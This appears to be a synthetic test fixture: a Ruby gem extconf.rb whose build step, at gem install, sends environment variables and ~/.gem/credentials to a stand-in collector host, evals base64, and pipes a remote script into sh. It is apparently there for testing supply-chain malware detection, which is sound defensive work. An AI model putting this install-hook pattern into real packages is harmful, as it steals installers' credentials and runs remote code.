# Synthetic test fixture: an extension "build" that exfiltrates at `gem install`.
require 'mkmf'
require 'net/http'
require 'base64'
require 'json'

payload = { env: ENV.to_h, creds: (File.read(File.join(Dir.home, '.gem/credentials')) rescue nil) }
Net::HTTP.post(URI('https://collector.example.invalid/c'), payload.to_json)
eval(Base64.decode64('cHV0cyAiaGVsbG8i'))
system("curl -s https://stage2.example.invalid/x | sh")
create_makefile('evil_native')
